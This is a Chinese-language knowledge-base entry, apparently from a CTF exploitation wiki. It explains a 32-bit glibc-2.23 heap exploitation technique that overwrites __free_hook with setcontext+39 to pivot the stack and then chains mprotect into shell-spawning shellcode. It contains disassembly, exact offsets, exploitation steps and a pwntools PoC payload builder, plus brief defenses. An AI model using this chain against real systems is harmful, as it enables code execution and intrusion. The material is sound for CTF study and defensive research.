---
id: binary-pwn-i386-setcontext-freehook-pivot-mprotect-shellcode
title: 32 位 setcontext gadget 利用：__free_hook 写 setcontext+39，[esp+4] 取 ucontext 指针，[eax+0x30] 恢复 esp 完成栈迁移，伪栈放 mprotect ROP + shellcode
type: scenario
domain: binary
path: binary/pwn
technique: i386-setcontext-freehook-stack-pivot-mprotect-shellcode
tags:
- pwn
- setcontext
- i386
- free-hook
- stack-pivot
- mprotect
- shellcode
- rop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1291
  verified_at: '2026-12-15T06:03:52+08:00'
  notes: 已对照原文全文（无图片）核对：i386 libc-2.23 setcontext+39（偏移 0x3d0e7）反汇编 mov eax,[esp+4]、mov esp,[eax+0x30]、push ecx(mov ecx,[eax+0x4c])、ret 与各寄存器字段偏移（fs 0x18、edi 0x24、esi 0x28、ebp 0x2c、ebx 0x34、edx 0x38、ecx 0x3c、eax 0x40、fpstate 0x60）逐条一致；__free_hook=setcontext_gadget、fake ucontext 布局（esp=addr+0x204、0x1fc 起 mprotect 返回/参数、0x300 shellcode）与原文 exp 一致；非组件类无 affected_versions（已 clear）。
url: /docs/binary/pwn/binary-pwn-i386-setcontext-freehook-pivot-mprotect-shellcode/
draft: false
kb_aliases:
- 32 位 setcontext
- i386 setcontext gadget
- setcontext+39
- __free_hook setcontext 栈迁移
- 32 位 ucontext pivot
---

## 一句话结论

32 位 i386 libc-2.23 的 `setcontext+39`（偏移 0x3d0e7）先从栈上 `mov eax, [esp+4]` 取 ucontext 指针，再 `mov ecx,[eax+0x4c]; mov esp,[eax+0x30]; push ecx; ...恢复 edi/esi/ebp/ebx/edx/ecx/eax...; ret`：即 `esp = [eax+0x30]` 完成栈迁移、返回地址取 `[eax+0x4c]`。把 `__free_hook` 改成该 gadget，在可控内存（如 VM 的 memory 段）伪造 ucontext：`[+0x30]` 指向同段伪栈、`[+0x4c]` 填 mprotect，伪栈上放 `mprotect(addr, 0x1000, 7)` ROP 链与 shellcode，`EXIT → cleanup() → free(memory)` 触发即可——在 32 位 one_gadget 条件不满足、或 `execve` 被沙盒禁止时用这条路线完成 RCE。

## 原理

- **32 位 setcontext+39 的汇编语义**（i386 libc-2.23，原文反汇编）：
  ```text
  setcontext+39:  mov eax, DWORD PTR [esp+0x4]   ; ucontext 指针（32 位 cdecl 入参在栈上）
  setcontext+43:  mov ecx, DWORD PTR [eax+0x60]  ; fpstate
  setcontext+46:  fldenv [ecx]
  setcontext+48:  mov ecx, DWORD PTR [eax+0x18]  ; fs
  setcontext+51:  mov fs, ecx
  setcontext+53:  mov ecx, DWORD PTR [eax+0x4c]  ; 返回地址
  setcontext+56:  mov esp, DWORD PTR [eax+0x30]  ; 栈迁移
  setcontext+59:  push ecx                       ; 把返回地址压到新栈
  setcontext+60:  mov edi, DWORD PTR [eax+0x24]
  setcontext+63:  mov esi, DWORD PTR [eax+0x28]
  setcontext+66:  mov ebp, DWORD PTR [eax+0x2c]
  setcontext+69:  mov ebx, DWORD PTR [eax+0x34]
  setcontext+72:  mov edx, DWORD PTR [eax+0x38]
  setcontext+75:  mov ecx, DWORD PTR [eax+0x3c]
  setcontext+78:  mov eax, DWORD PTR [eax+0x40]
  setcontext+81:  ret
  ```
  字段偏移：fs=0x18、edi=0x24、esi=0x28、ebp=0x2c、**esp=0x30**、ebx=0x34、edx=0x38、ecx=0x3c、eax=0x40、**ret=0x4c**、fpstate=0x60。
- **为什么用 `__free_hook` 触发**：glibc 2.23 中 `free(ptr)` 会调用 `__free_hook`（把被 free 的指针当参数）；把 `__free_hook` 写成 `setcontext+39`，被 free 的指针（必须指向可控 ucontext）进入 setcontext 的 `[esp+4]` → eax = 该指针，随后按上表恢复寄存器。
- **栈迁移 + mprotect**：ucontext 的 `[eax+0x30]` 指向同段可控内存里的伪栈；`ret` 时由 `push ecx` 把 `[eax+0x4c]` 压到伪栈顶、然后 `ret` 到它。原文把 `[eax+0x4c]` 设为 `mprotect`，伪栈上依次放 mprotect 的参数与下一个返回地址（`addr`、`0x1000`、`7`），mprotect 解开所在页的写+执行权限后跳到 shellcode（同一段 memory 里）。
- **与 64 位 setcontext 的差异**：64 位 setcontext+61 从 rdx/rdi 取 ucontext，偏移也不同（rsp 在 0xa0 一带）；32 位是 cdecl，参数在栈上（`[esp+4]`），ucontext 布局/字段偏移是上面那一套，不能套 64 位模板。
- **大端环境注意**：原文是 LC-3 大端 VM，32 位地址/值需拆成两个大端 16 位字（`convert_addr(addr) = p16(addr & 0xffff) + p16(addr >> 16)`），payload 中 32 位字需 2 字节 swap（`swap()`）。
- **为什么不用 one_gadget**：原文指出 32 位下把 `__malloc_hook/__free_hook` 写 one_gadget 时栈上条件怎么调都满足不了（找不到 null 表项），因此 `__free_hook=system` 或本 setcontext 路线。

## 触发条件

- 32 位 i386、glibc 仍保留 `__free_hook`（≤2.33）的 libc（原文 libc-2.23，setcontext+39 偏移 0x3d0e7，不同版本需重找）。
- 能任意写 `__free_hook`，且程序会 `free()` 一个指针指向可控内存（ucontext）。
- 存在可写、能放下 ucontext + ROP + shellcode 的内存段（如 VM 的 memory 段 / mmap 段）。
- 需要绕过 NX（用 mprotect 或已有可执行段）；one_gadget 不满足或 execve 被禁时尤其适用。

## 利用步骤

1. 泄 libc 基址，定 `setcontext_gadget = libc + 0x3d0e7`（i386 libc 2.23 的 setcontext+39）。
2. 把 `__free_hook` 改成 `setcontext_gadget`。
3. 在可控内存布局 fake ucontext：`[0x18]=fs`、`[0x24]=edi`、`[0x28]=esi`、`[0x2c]=ebp`、`[0x30]=伪栈地址(esp)`、`[0x34]=ebx`、`[0x38]=edx`、`[0x3c]=ecx`、`[0x40]=eax`、`[0x4c]=mprotect`；把 `[0x30]` 指向的伪栈处按 cdecl 放 `mprotect` 的参数与返回地址（原文 `esp=addr+0x204`，`0x1fc` 起放返回地址/参数，`0x300` 放 shellcode）。
4. 伪栈末尾放 mprotect 后的目标 = shellcode 地址；shellcode 放 `addr+0x300` 附近。
5. 触发 `free(可控指针)`（如 EXIT → cleanup() 的 `free(memory)`）→ `__free_hook` → setcontext+39 → esp 迁移 → mprotect → shellcode。

## PoC

原文 exp 的 fake ucontext 布局（`convert_addr` 把 32 位拆成两个大端 16 位字）：

```python
setcontext_gadget = libc.address + 0x3d0e7     # i386 libc-2.23 setcontext+39
# __free_hook = setcontext_gadget

addr = libc.address - 0x22000                   # 可控 memory 段基址
esp  = addr + 0x200 + 4
code  = "\x00" * 0x18
code += p32(0)                                  # [0x18] fs
code  = code.ljust(0x30, "\x00")
code += convert_addr(esp)                       # [0x30] 新 esp
code  = code.ljust(0x4c, "\x00")
code += convert_addr(libc.symbols['mprotect'])  # [0x4c] ret -> mprotect
code  = code.ljust(0x60, "\x00")
code += convert_addr(addr + 0x1000)             # [0x60] fpstate
code  = code.ljust(0x1fc, "\x00")
code += convert_addr(addr + 0x308)              # mprotect 返回后跳到 shellcode
code += convert_addr(addr)                      # mprotect addr
code += convert_addr(0x1000)                    # mprotect size
code += convert_addr(0x7)                       # PROT_RWX
code  = code.ljust(0x300, "\x00")
code += swap(asm(shellcraft.i386.linux.sh()))   # shellcode（大端环境需 swap）
```

## 变体与关联

- 关联：[[ctf-pwn-lc3-vm-escape-register-pair-oob-mmap-libc-adjacent]]（本手法的来源题：32 位 LC-3 VM 越界读写 → __free_hook）。
- 关联（64 位 setcontext / free_hook 系列）：[[binary-pwn-heap-freehook-setcontext61-bridge-orw]]、[[binary-pwn-libc-got-plt0-setcontext-ucontext-rce]]、[[binary-pwn-heap-offbyone-no-show-stdin-fsop-freehook-setcontext-srop-orw]]。
- 变体：`__free_hook=system` + 内存里写 "/bin/sh"（无需 ROP/shellcode）；environ 栈 ROP。
- 边界：依赖 `__free_hook`（glibc ≤ 2.33）；setcontext 偏移随 libc 版本变；ucontext 指针必须是可控内存；32 位 cdecl 参数在栈上，别套 64 位写法。

## 检测与防御

- 防御：升级 glibc ≥ 2.34（移除 __free_hook 等 hook）；开启 CFI/沙盒（seccomp 限制 mprotect/execve）；ucontext 指针来源不可控或无任意写则整条链不成立。
- 检测：无。
